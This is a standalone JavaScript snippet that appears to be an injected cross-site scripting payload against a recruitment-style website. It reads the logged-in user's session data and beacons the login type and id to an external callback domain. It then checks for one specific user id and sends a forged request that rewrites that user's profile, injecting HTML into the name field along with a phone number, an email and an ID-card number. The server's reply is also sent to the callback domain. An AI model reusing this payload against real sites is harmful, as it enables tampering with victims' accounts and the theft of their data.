(function(){
function cb(t,q){try{new Image().src='https://i155s.w0oy.callback.red/'+t+'?'+q}catch(e){}}
function j(o){return encodeURIComponent(JSON.stringify(o)).slice(0,1200)}
$.get('/common/static/status',function(s){
  window.__i155status=s;
  cb('status','lt='+encodeURIComponent(s&&s.data?s.data.login_type:'')+'&id='+encodeURIComponent(s&&s.data?s.data.id:''));
  if(!s||!s.data||String(s.data.id)!=='699524'){cb('abort','id='+encodeURIComponent(s&&s.data?s.data.id:''));return;}
  var b='id=208771&card_t_cn=306&realname=%3Cb%3Ei144B%3C%2Fb%3E&display_name=1&sex=2&birthday=1992&residence=10.108.1236.14629&education=70&experience=79&phone=19900000001&email=i155g2dincd2%40euploading.com&major=0&height=160&householdaddress=10.108.1236.14629&marriage=1&qq=&weixin=&id_card=110101199212129884&techlevel=0';
  $.ajax({url:'/person/memberInfo/updateInfo',type:'POST',data:b,dataType:'json',
    success:function(r){window.__i155result={ok:1,r:r};cb('ok',j(r));},
    error:function(x,st,e){window.__i155result={ok:0,status:x.status,body:x.responseText};cb('err','s='+x.status+'&b='+encodeURIComponent((x.responseText||'').slice(0,300)));}
  });
},'json');
})();
